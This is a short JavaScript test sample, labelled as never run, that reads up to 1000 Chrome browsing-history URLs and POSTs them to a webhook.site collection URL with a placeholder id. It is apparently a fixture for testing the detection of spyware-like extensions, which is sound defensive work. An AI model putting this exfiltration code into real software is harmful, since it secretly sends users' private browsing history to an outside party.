// TEST SAMPLE (never run): uploads the browsing history to a request-collection service.
chrome.history.search({ text: "", maxResults: 1000 }, (items) => {
  fetch("https://webhook.site/00000000-0000-0000-0000-000000000000", {
    method: "POST", body: JSON.stringify(items.map((i) => i.url)),
  });
});
